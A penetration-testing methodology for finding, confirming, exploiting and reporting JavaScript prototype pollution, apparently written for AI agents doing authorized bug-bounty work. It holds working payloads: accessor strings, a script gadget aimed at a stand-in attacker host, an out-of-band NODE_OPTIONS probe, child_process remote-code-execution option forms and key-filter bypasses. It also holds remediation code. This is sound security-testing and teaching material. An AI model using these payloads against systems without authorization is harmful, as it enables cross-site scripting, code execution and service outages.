---
class: prototype-pollution
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
last-refresh: "2026-12-15"
source: "authored to vault conventions; facts verified against upstream sources 2026-12-02; supplement 1 2026-12-15: Express ETag and Fastify content-type detection oracles, JSON unicode-escape filter bypass, child_process env gadget variant, four advisory-verified product CVEs, tool names — rewritten from aw-junaid/bug-bounty methodology (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only"
provenance: "upstream facts: PortSwigger Web Security Academy (Prototype pollution client-side and server-side; server-side black-box detection — status/json-spaces/charset overrides; RCE via child_process shell/execArgv/input; accessed 2026-12-02), Node.js CLI documentation (--disable-proto=delete|throw; accessed 2026-12-02), MDN (Object.create(null), Object.freeze, JSON.parse __proto__ handling, Map; accessed 2026-12-02), USENIX Security '23 Node gadget research (Scherbakov et al.; accessed 2026-12-02), HackTricks + PortSwigger Daily Swig (Node RCE gadgets, Python class pollution sibling; accessed 2026-12-02); corpus: 3 writeup files (marker-gated; internal coverage ledger); supplement 1 2026-12-15: rewritten from aw-junaid/bug-bounty (Prototype Pollution methodology + cheat sheet; MIT; accessed 2026-12-15) — additions-only, deltas verified against NVD/GHSA/vendor advisories and YesWeHack research"
---

# Prototype Pollution Methodology

Companion overview: [[prototype-pollution]]. Tools are named in prose;
the tools vault owns their reference pages. Ecosystem-specific gadget
catalogs (the full Node `child_process` chain and its version gates,
template-engine render gadgets, Python `__globals__` chains, named
library CVE exploitation) live in the technology vault's units — this
methodology owns the class-generic path: find the write, confirm the
write, find a gadget, defeat the key filter, report the chain.

Scope discipline, every phase: single-request, low-volume probing.
Server-side pollution persists for the life of the process and polluting
a real property can break the application or take the server down — use
only non-destructive probe properties (below) against shared
environments, prefer a staging instance for anything that writes a
property the framework actually reads, and never pollute a property whose
side effect you have not reasoned through. Gadget exploitation that
changes state or executes commands is gated on explicit authorization,
and stops at proof.

## 1. The prototype-pollution model in one page

Three independent facts make a report: a **source** (an input that writes
arbitrary keys onto a prototype), a **gadget** (code that reads an
inherited property it assumed unset or trusted), and a **sink** (the
dangerous operation the gadget feeds). The source alone is the
vulnerability; the gadget-plus-sink is the impact, and each is evidenced
separately. Work the chain in order: find the write, confirm the write,
find a gadget, defeat the key filter, report the chain.

### Where the money is (triage priority)

| Priority | Position | Why it pays |
|---|---|---|
| 1 | Server-side pollution + a `child_process` spawn in the app or its deps | Prototype → RCE with a standard-library gadget; highest impact |
| 2 | Client-side pollution + an HTML/script-write gadget | DOM XSS, no server bug needed; reliably report-grade |
| 3 | Server-side pollution + a security-decision gadget (auth, access-control flag read with a truthy default) | Logic bypass / privilege change |
| 4 | Pollution reaching a template/render options bag | SSTI-class execution via an inherited render option (dispatch to the template unit) |
| 5 | Confirmed pollution, no gadget yet found | Integrity finding; report as such, keep hunting gadgets |
| 6 | Pollution of a real framework property only (DoS) | Lowest value, highest collateral — do not weaponize on shared infra |

### Triage intake — four answers that set the plan

1. **Client-side or server-side?** Client-side pollution resets on
   refresh and is inspectable in the console — cheap to confirm and to
   hunt gadgets. Server-side persists, is blind, and is DoS-adjacent —
   confirm non-destructively.
2. **What is the source shape?** Query/fragment string, JSON body, form
   body, web message, or an internal merge of user-influenced config?
   This decides the accessor syntax (bracket vs dot) and whether you get
   in-band reflection.
3. **Is there a known-vulnerable dependency?** Fingerprint jQuery,
   lodash, and any merge/extend/clone library and its version first — a
   named CVE with a version gate is the faster path.
4. **What gadgets are reachable?** Client: HTML/script-write sinks in the
   page and its libraries. Server: does the app (or any dependency)
   spawn a child process, render a template, or branch on an
   options/flag object?

## Phase 0 — Find the source (the prototype write)

### 0.1 The vulnerable code shape

The write is always a recursive copy of an untrusted nested key path into
a destination object. Reading cues — but confirm the path, names lie:

| Vocabulary in code / routes | How to read it |
|---|---|
| merge, deepMerge, mergeWith, extend, deepExtend, assign | Recursive copy — the core sink; does it block `__proto__`/`constructor`? |
| clone, deepClone, cloneDeep, copy | Deep clone that reassigns by key can pollute like merge |
| set, setByPath, setWith, _.set, dot-prop, lodash.set | Path assignment — `a.b.c` or `a[b][c]`; `__proto__.x` lands on the prototype |
| defaults, defaultsDeep, options, config, settings | Options assembly — both a source (merge) and where gadgets read |
| parse, qs, querystring (extended mode), bodyParser | Parser that builds nested objects from `a[b]=c` — feeds the merge |

### 0.2 Source lexicon per transport

Inject the accessor in every position a nested key can appear. Both
notations, because the parser decides which one nests:

    # query string / URL fragment (client-side routers, analytics)
    ?__proto__[canary]=polluted
    ?__proto__.canary=polluted
    ?constructor[prototype][canary]=polluted

    # JSON body (APIs, web messages, import features)
    {"__proto__":{"canary":"polluted"}}
    {"constructor":{"prototype":{"canary":"polluted"}}}

    # form-urlencoded body
    __proto__[canary]=polluted

Place the canary into: every URL parameter, the fragment/hash, each JSON
field (and the top level), web-message payloads, and any stored config
you can edit and have re-merged later. The constructor form matters
because it is the accessor that survives `__proto__` blocklists and
`--disable-proto` (Phase 3).

### 0.3 First 15 minutes checklist

- Inventory every parser that builds nested objects from user input.
- Fingerprint jQuery / lodash / merge-extend-clone libraries and
  versions for known CVEs.
- Drop a canary (Phase 1) into every source in both notations in one pass.
- Note each reachable gadget candidate: page HTML/script writes
  (client), child-process spawns / template renders / flag reads
  (server).

## Phase 1 — Confirm with a canary

### 1.1 Client-side — the console check

Inject `?__proto__[canary]=polluted` via the source, then in the browser
console read the prototype directly:

    Object.prototype.canary        // "polluted"  -> pollution confirmed
                                   // undefined   -> this attempt failed

If bracket notation fails, retry with dot notation
(`?__proto__.canary=polluted`) — the parser may expect the other form.
Confirm on a fresh object too: `({}).canary` returning `"polluted"` is
the inheritance made concrete. A refresh clears it; re-inject per test.

### 1.2 Server-side — non-destructive detection decision table

You cannot read `Object.prototype` on the server and you must not break
it. Pollute a property the framework reads *for formatting or metadata*,
so the effect is observable and reversible. Decision table for a Node/
Express-class stack (probe each; behavior is framework-specific):

| Probe property (inside `__proto__`) | Payload value | Observable confirmation | Reversible |
|---|---|---|---|
| `json spaces` | `10` | A subsequent JSON response gains that many spaces of indentation (compare raw bytes, not a prettified view) | Reset to default removes it — the safest probe |
| `status` | an obscure code in 400–599 | Trigger an error afterward; the error response carries your status code (outside 400–599 Node falls back to 500 — inconclusive) | Reset to default |
| `content-type` | `application/json; charset=utf-7` | A field containing a UTF-7 string (e.g. `+AGYAbwBv-` for `foo`) decodes in a later response; works even when the request set its own charset | Reset to default |

The `json spaces` override is the default first probe: it is turned on
and off by resetting the value, so it does not leave the process
poisoned. Inspect the raw response bytes — client prettifiers normalize
the very indentation you are measuring.

### 1.3 Out-of-band decision table (when the write is blind)

Where no reflection and no formatting oracle is available, drive an
out-of-band signal through a gadget rather than the pollution itself. The
canonical blind server-side probe pollutes a `child_process` option that
the app's own spawn will read, pointing a network-touching option at a
canary domain:

    "__proto__": { "shell":"node",
      "NODE_OPTIONS":"--inspect=CANARY.COLLABORATOR-DOMAIN" }

Interpretation:

- **OAST interaction fires** — a spawn occurred *and* read inherited
  options: pollution confirmed and a child-process gadget is present
  (go to 2.3). Attribute the interaction to the app before claiming it.
- **No interaction, formatting oracle still works** — pollution is real
  but no spawn ran in the window: confirm via 1.2, keep hunting gadgets.
- **Nothing at all** — dead source, filtered keys, or a null-prototype /
  `Map` target. An absent signal is not a clean surface.

### 1.4 Evidence discipline

Record per claim: the exact source and notation, the probe property and
its observed effect, the observation window, and whether you reset the
property. Keep three facts separate — *pollution* (the prototype was
written), *gadget* (an inherited property was read by other code), and
*sink* (a dangerous effect resulted). A confirmed canary establishes
only the first. Promoting "pollution" to "RCE" without a demonstrated
gadget-to-sink path is the recurring over-claim in this class.

## Phase 2 — Map the capability (find a gadget)

Pollution with no gadget is a real but low-severity integrity finding.
The gadget hunt is where impact is made.

### 2.1 What a gadget looks like

Any read of a property the code assumes is absent or trusted, feeding a
sensitive operation:

    let x = config.option || defaults.option;   // you supply config.option
    if (opts.isAdmin) { ... }                    // you supply opts.isAdmin
    element.innerHTML = settings.template;       // you supply settings.template

Pollute `Object.prototype.option` / `.isAdmin` / `.template` and the
inheriting read picks up your value. Gadgets usually live in third-party
libraries, so the same pollution reaches different sinks per app.

### 2.2 Client-side — toward DOM XSS

Hunt a polluted property that flows into an HTML or script-execution
sink. The archetype is a script-source gadget: a library reads a
config property that is normally unset and uses it as a script URL —

    let transport_url = config.transport_url || defaults.transport_url;
    script.src = `${transport_url}/example.js`;

then

    ?__proto__[transport_url]=//ATTACKER-HOST
    ?__proto__[transport_url]=data:,alert(document.domain);//

loads attacker script. Other sink families to trace a polluted property
into: `innerHTML`/`outerHTML`/`insertAdjacentHTML`, `document.write`,
element `src`/`href`/`srcdoc`, `eval`/`Function`/`setTimeout(string)`,
jQuery `$(...)` HTML parsing, and sanitizer *configuration* (polluting an
option that re-enables a blocked tag/attribute). The browser-API lab
family (e.g. `fetch` options, `Object.defineProperty` descriptors) shows
pollution reaching native sinks too. Let DOM Invader enumerate both
sources and gadgets first; verify its proof-of-concept by hand.

### 2.3 Server-side — toward RCE via child_process

Node's `child_process` normalization reads inherited properties, so a
polluted prototype injects options into a spawn the app makes for its own
reasons — a standard-library gadget needing no app code. The forms,
by the spawn API the app uses:

- **`spawn`/`exec` + `NODE_OPTIONS`** — pollute `NODE_OPTIONS` so the
  child Node process runs attacker-chosen startup (`--require` /
  `--import` a module or `data:` URL; version-dependent). Detect first
  with the `--inspect=CANARY` form in 1.3.
- **`fork` + `execArgv`** — `execArgv` is the child's argument array;
  `"execArgv":["--eval=require('<module>')"]` runs arbitrary JavaScript
  in the child.
- **`execSync` + `shell`/`input`** — `execSync` takes no `execArgv`, so
  pollute both `shell` (an executable name only, run with `-c`) and
  `input` (fed to the child's stdin), e.g. `"shell":"vim",
  "input":":! <command>\n"`.

These are version-fragile — Node changes to argument normalization have
broken individual techniques — so confirm the target's Node version and
treat the exact chain as owned by the technology vault's Node unit. Other
server gadget families: template-engine render options (an inherited
option that enables code evaluation — dispatch to the server-side
template injection class), security/flag reads (an inherited truthy
`isAdmin`/`authenticated`/`debug`), and library options bags generally.

### 2.4 The Python sibling

Where the stack is Python, the same class appears as "class pollution": a
recursive `setattr`-based merge reaches `__class__`, `__init__`, and
`__globals__`, letting you alter other classes, functions, and modules
(e.g. a framework's secret key via a `__globals__` chain, or environment
variables reached through an imported `subprocess`). The model transfers;
the accessor keys and gadgets are Python-specific — the technology
vault's python unit owns the chains.

## Phase 3 — Defeat the key filter

A naive defense strips or blocks the dangerous keys. Each has a
disagreement that defeats it.

| Defense | The disagreement that defeats it | Technique |
|---|---|---|
| Blocklists the literal `__proto__` | A single non-recursive strip leaves a reassembled key | `__pro__proto__to__` → stripping `__proto__` once yields `__proto__` |
| Blocks `__proto__` only | `constructor.prototype` is the equivalent accessor | `?constructor[prototype][x]=1` / `{"constructor":{"prototype":{"x":1}}}` |
| Sanitizes one notation | Parser accepts the other | Switch bracket ↔ dot: `__proto__[x]` vs `__proto__.x` |
| Decodes once, checks before decode | A later decode hop reconstitutes the key | URL-encode / double-encode the accessor where a decode layer follows the check |
| `--disable-proto=delete`/`throw` (Node) | Only neutralizes the `__proto__` accessor, not `constructor.prototype` | Use the constructor accessor |
| `Object.freeze(Object.prototype)` | Freeze is shallow — only the frozen object is protected | Target a different unfrozen prototype in the chain (e.g. a specific class's prototype) or a nested object value |

Combine freely — the filter and the assigner only have to disagree once.
Record which accessors die; that map is the filter's signature and tells
you which survive for exploitation.

## Phase 4 — Report

### 4.1 Impact framing

Report the pollution and each consequence as separate, chained claims:
**source (who can write which keys from where) → the prototype write
(demonstrated) → the gadget (which inherited property was read by what
code) → the sink (the demonstrated effect) → unverified dependencies.**
A report that says only "the prototype can be polluted" undersells a
demonstrated DOM XSS and oversells an unproven RCE. State what you
actually drove to a sink; keep gadget-dependent impact that you did not
demonstrate as a named, unverified dependency.

Illustrative chains (format, not a scoring table):

- unauthenticated query-string source → `Object.prototype` write
  confirmed in console → library reads inherited `transport_url` → script
  `src` set to attacker origin → **DOM XSS**, demonstrated.
- unauthenticated JSON source → non-destructive server-side pollution
  confirmed (`json spaces`) → app spawns a child process reading
  inherited `NODE_OPTIONS` → OAST + command execution demonstrated →
  **RCE**; scope bounded by the worker identity (state it).
- authenticated source → pollution confirmed → no gadget demonstrated →
  **integrity finding**; impact escalates only with a shown gadget.

If the program requests CVSS, record both score and vector, and
distinguish impact on the vulnerable system from impact on systems
reached through a gadget.

### 4.2 Evidence to capture

- The exact source request (parameter/field, notation) and the response
  or console read proving the prototype was written.
- For server-side: the non-destructive probe used, the before/after
  observable (raw bytes for `json spaces`), and confirmation you reset
  the property.
- For a gadget: the inherited property name, the code or library that
  reads it, and the sink effect (rendered XSS proof, OAST interaction
  with attribution, command output) — captured with test payloads only.
- The Node/library versions, since gadget availability is version-gated.

### 4.3 Remediation (report-grade)

**Block the accessor keys at the merge.** A recursive copy must refuse
`__proto__`, `constructor`, and `prototype` as keys at every level, not
once at the top.

```javascript
// VULNERABLE — recursive merge assigns any key, including __proto__
function merge(target, source) {
  for (const key in source) {
    if (typeof source[key] === 'object' && source[key] !== null) {
      target[key] = merge(target[key] || {}, source[key]);
    } else {
      target[key] = source[key];       // __proto__ resolves to the prototype
    }
  }
  return target;
}
```

```javascript
// SECURE — refuse prototype-addressing keys at every recursion level
const BLOCKED = new Set(['__proto__', 'constructor', 'prototype']);

function merge(target, source) {
  for (const key of Object.keys(source)) {
    if (BLOCKED.has(key)) continue;                 // drop, do not assign
    const val = source[key];
    if (val && typeof val === 'object') {
      if (!Object.prototype.hasOwnProperty.call(target, key)) target[key] = {};
      merge(target[key], val);
    } else {
      target[key] = val;
    }
  }
  return target;
}
```

Structural defenses, stronger than key filtering because they remove the
chain the write needs:

- **Store user-keyed data in a `Map`**, which has no prototype to pollute
  and is documented safe for user-provided keys, or in a null-prototype
  object (`Object.create(null)` / `{__proto__:null}`) used as the merge
  target.
- **`Object.freeze(Object.prototype)`** blocks writes to the base
  prototype (shallow — it does not protect other prototypes).
- **Node `--disable-proto=delete` (or `throw`)** removes the `__proto__`
  accessor process-wide — but combine with key filtering, since it does
  not stop the `constructor.prototype` accessor.
- **Validate against a schema** so unexpected keys (the accessors among
  them) are rejected before any merge.

Gadget-side, independently: do not read security-relevant or sink-bound
options from objects that inherit from a polluteable prototype; read them
from own-property checks or null-prototype config.

## Appendix — tool mapping (tools vault owns the pages)

- **DOM Invader** (Burp's built-in browser) — automatically tests for
  client-side prototype-pollution sources while browsing and scans for
  gadgets, generating a DOM XSS proof-of-concept in some cases; the
  fastest client-side triage.
- **Server-Side Prototype Pollution Scanner** (PortSwigger BApp) —
  implements the non-destructive body-scan techniques (status, json
  spaces, charset and related) for black-box server-side detection.
- **Burp Repeater / Collaborator** — manual source injection and the
  out-of-band channel for blind server-side confirmation (1.3); retain
  the correlation identifier and attribute the interaction.
- **Browser console** — the ground-truth client-side check
  (`Object.prototype.<canary>`); no substitute for confirming the write.
- **Parameter/gadget wordlists (e.g. ppmap-style lists)** — vocabulary
  aids for source and gadget names, not proof that a property is a
  gadget.

## References

- PortSwigger Web Security Academy — Prototype pollution (overview,
  client-side, sources/gadgets, filter bypass): https://portswigger.net/web-security/prototype-pollution — accessed 2026-12-02.
- PortSwigger Web Security Academy — Server-side prototype pollution
  (black-box detection: status / json spaces / charset overrides; RCE via
  `child_process` shell/execArgv/input): https://portswigger.net/web-security/prototype-pollution/server-side — accessed 2026-12-02.
- Node.js CLI documentation — `--disable-proto=delete|throw`: https://nodejs.org/api/cli.html — accessed 2026-12-02.
- MDN — `Object.create` (null prototype), `Object.freeze` (shallow),
  `JSON.parse` (`__proto__` kept as own property), `Map` (safe for
  user-provided keys): developer.mozilla.org — accessed 2026-12-02.
- USENIX Security '23 — server-side/Node prototype-pollution gadget
  research (sinks, Node-API gadgets, exploitation to RCE): https://www.usenix.org — accessed 2026-12-02.
- jQuery `extend` CVE-2019-11358 (fixed 3.4.0) and lodash
  `defaultsDeep`/`merge` CVE-2019-10744 (fixed 4.17.12) — historical
  library archetypes; vendor/NVD advisories, accessed 2026-12-02.
- HackTricks + PortSwigger Daily Swig — Node RCE gadget forms and the
  Python class-pollution sibling (`__class__`/`__globals__` chains) —
  accessed 2026-12-02.

## Supplement (2026-12-15) — additions from a third-party prototype-pollution methodology

Source: aw-junaid/bug-bounty (Prototype Pollution methodology plus
cheat sheet; MIT; accessed 2026-12-15), rewritten to vault conventions.
Diff verdict: source shapes and both notations, the console canary, the
`json spaces`/`status`/charset detection table, the `child_process`
gadget forms, DOM Invader usage, key-filter bypasses, the Python
sibling, and remediation are already covered in Phases 0–4; only the
deltas below survive. The sources' per-library client-side gadget
payloads (lodash `sourceURL`, Vue directives, Handlebars, Pug) are
gadget-catalog material owned by the technology vault's units and were
not imported; a mixed-case accessor (`__PROTO__` — property names are
case-sensitive, so it pollutes nothing) and an unverified `ppfuzz 2.0`
feature set were refused. Oracle facts verified against the YesWeHack
research post; CVE facts against NVD/GHSA/vendor advisories
(2026-12-15).

### Two more black-box server-side oracles (extend the 1.2 table)

- **Express conditional-request oracle** (documented against Express
  4.18.2) — capture the response ETag, deliver the pollution payload,
  then resend the original request with `If-None-Match`. A clean
  process answers `304 Not Modified`; a polluted one re-answers `200`
  with the same ETag, because the conditional-match path now reads a
  property the prototype supplies. Reset as with the other probes.
- **Fastify content-type reflection oracle** (documented against
  Fastify 4.13.0) — send the probe request with an extra Content-Type
  parameter (`Content-Type: application/json; polluted=true`); a
  polluted process reflects the extra parameter back in the response's
  Content-Type, a clean one does not.

Both extend the principle behind the existing table — pollute a
formatting or negotiation property the framework reads and observe it
in a response — and both are fingerprint-gated (Express versus
Fastify) like the rest of the table.

### Filter addition — JSON unicode-escaped accessor names

A key filter matching the literal `__proto__` against the raw JSON text
is defeated by JSON unicode escapes: the payload key
`\u005f\u005fproto\u005f\u005f` reconstructs to `__proto__` inside the
JSON parser, after the check ran. Same decode-hop disagreement as the
URL-encoding row of Phase 3 — the check and the parser disagree about
one decode layer.

### `child_process` — the `env` variant (extend 2.3)

Beyond the three forms in 2.3: polluting `env` supplies an inherited
environment object to any spawn, so `NODE_OPTIONS` startup flags
(`--require`/`--import` a module or data URL, or a
`/proc/self/fd`-style self-reference) ride into child Node processes
through the environment rather than the option property. Same
version-fragility as the sibling forms; the exact chains remain the
technology vault's Node unit.

### Class instances in product history (advisory-verified 2026-12-15)

- **@orpc/client before 1.13.6, CVE-2026-28794** (fixed 1.13.6) — the
  RPC client's JSON deserializer
  (`StandardRPCJsonSerializer.deserialize`) accepted `__proto__` and
  `constructor` keys carried in its `meta` and `maps` arrays, giving
  unauthenticated callers an `Object.prototype` write that persists for
  the process lifetime (CWE-1321). A JSON-body source of exactly the
  0.2 shape, in a modern package.
- **Qwik @builder.io/qwik-city before 1.19.0, CVE-2026-25150** (fixed
  1.19.0) — the `formToObj` middleware built nested objects from
  dot-notation form field names without rejecting the accessor keys:
  unauthenticated POST bodies pollute `Object.prototype`. A form-body
  source; dot-notation parsers deserve the same suspicion as the
  query-string parsers of 0.1.
- **utils-extend 1.0.8, CVE-2024-57077** — a plain `extend()` merge
  that accepts a `__proto__` payload: the merge-utility archetype at
  library scale. (The sources also cite this as CVE-2026-57077 — a
  misdated duplicate ID that resolves nowhere; the 2024 record is the
  real one.)
- **Adobe Acrobat Reader, CVE-2026-34621** (through 24.001.30356 and
  through 26.001.21367; CISA KEV) — prototype pollution inside the
  PDF JavaScript engine reaching arbitrary code execution from a
  crafted document. The class lives in any ECMAScript host:
  fingerprint the scripting environment — browser, Node, or an
  engine-embedded host — not just the web framework.

### Appendix addition

- **pp-finder** (YesWeHack) — static analysis of a JavaScript codebase
  for gadget candidates (reads of properties that may be inherited):
  the code-analysis complement to DOM Invader's dynamic scan. The
  client-side source sweepers (PPScan, ppfuzz, ppmap-class
  URL/fragment scanners) batch the canary injection across pages —
  vocabulary and sweep aids, still not proof a property is a gadget.
